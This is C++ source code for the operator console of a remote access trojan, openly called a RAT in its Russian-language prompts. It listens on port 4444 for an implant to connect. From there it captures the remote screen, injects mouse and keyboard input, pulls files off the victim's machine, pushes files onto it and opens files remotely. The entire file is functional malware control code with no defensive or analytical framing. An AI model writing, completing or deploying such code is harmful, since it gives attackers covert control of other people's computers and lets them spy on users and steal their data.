#include <winsock2.h>
#include <windows.h>
#include <iostream>
#include <string>
#include <vector>
#include <fstream>
#include <thread>
#include <mutex>
#include <shellapi.h>
#include "protocol.h"
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "shell32.lib")

SOCKET sock;
std::mutex sendMtx;

void sendAll(const char* data, int len) {
std::lock_guard<std::mutex>
lock(sendMtx);
int total = 0;
while (total < len) {
int sent = send(sock, data + total, len - total, 0);
if (sent <= 0) break;
total += sent;
}
}

void sendType(uint8_t type) {
sendAll((char*)&type, 1);
}

void recvLoop() {
char type;
while (true) {
int got = recv(sock, &type, 1, 0);
if (got <= 0) break;

    if (type == MSG_FRAME) {
        uint32_t len;
        recv(sock, (char*)&len, 4, 0);
        std::vector<char> frame(len);
        int total = 0;
        while (total < (int)len) {
            int got = recv(sock, frame.data() + total, len - total, 0);
            if (got <= 0) break;
            total += got;
        }
        std::ofstream out("frame.jpg", std::ios::binary);
        out.write(frame.data(), frame.size());
        std::cout << "[+] скриншот сохранён: frame.jpg\n";
    } else if (type == MSG_FILE_DATA) {
        uint32_t len;
        recv(sock, (char*)&len, 4, 0);
        std::vector<char> data(len);
        recv(sock, data.data(), len, 0);
        std::ofstream out("download.bin", std::ios::binary);
        out.write(data.data(), data.size());
        std::cout << "[+] файл скачан: download.bin\n";
    }
}
}

void commandLoop() {
std::string cmd;
while (true) {
std::cout << "\n[1] скриншот\n[2] мышка (x y button)\n[3] клавиша (vk down)\n"
"[4] скачать файл (path)\n[5] загрузить файл (local remote)\n"
"[6] открыть файл (path)\n[0] выход\n> ";
std::getline(std::cin, cmd);
if (cmd == "0") break;
if (cmd == "1") {
sendType(MSG_SCREEN);
} else if (cmd == "2") {
int x, y, b;
std::cout << "x y button: ";
std::cin >> x >> y >> b; std::cin.ignore();
MouseEvent ev = {x, y, (uint8_t)b};
uint8_t t = MSG_MOUSE;
sendAll((char*)&t, 1);
sendAll((char*)&ev, sizeof(ev));
} else if (cmd == "3") {
int vk, down;
std::cout << "vk down: ";
std::cin >> vk >> down; std::cin.ignore();
KeyEvent ev = {(uint16_t)vk, (uint8_t)down};
uint8_t t = MSG_KEY;
sendAll((char*)&t, 1);
sendAll((char*)&ev, sizeof(ev));
} else if (cmd == "4") {
std::string path;
std::cout << "remote path: ";
std::getline(std::cin, path);
uint32_t len = path.size();
uint8_t t = MSG_FILE_DOWN;
sendAll((char*)&t, 1);
sendAll((char*)&len, 4);
sendAll(path.data(), len);
} else if (cmd == "5") {
std::string local, remote;
std::cout << "local remote: ";
std::getline(std::cin, local);
std::getline(std::cin, remote);
std::ifstream f(local, std::ios::binary);
if (!f) { std::cout << "нет файла\n"; continue; }
f.seekg(0, std::ios::end);
uint32_t size = (uint32_t)f.tellg();
f.seekg(0, std::ios::beg);
uint32_t len = remote.size();
uint8_t t = MSG_FILE_UP;
sendAll((char*)&t, 1);
sendAll((char*)&len, 4);
sendAll(remote.data(), len);
sendAll((char*)&size, 4);
std::vector<char> buf(65536);
while (f.read(buf.data(), buf.size()) || f.gcount()) {
sendAll(buf.data(), (int)f.gcount());
}
} else if (cmd == "6") {
std::string path;
std::cout << "remote path: ";
std::getline(std::cin, path);
uint32_t len = path.size();
uint8_t t = MSG_OPEN;
sendAll((char*)&t, 1);
sendAll((char*)&len, 4);
sendAll(path.data(), len);
}
}
}

int main() {
WSADATA wsa;
WSAStartup(MAKEWORD(2,2), &wsa);

SOCKET listenSock = socket(AF_INET, SOCK_STREAM, 0);
sockaddr_in server;
server.sin_family = AF_INET;
server.sin_port = htons(4444);
server.sin_addr.s_addr = INADDR_ANY;
bind(listenSock, (sockaddr*)&server, sizeof(server));
listen(listenSock, 1);
std::cout << "[*] ждём RAT...\n";
sock = accept(listenSock, nullptr, nullptr);
std::cout << "[+] подключён!\n";

std::thread recvT(recvLoop);
recvT.detach();

commandLoop();

closesocket(sock);
closesocket(listenSock);
WSACleanup();
return 0;
}
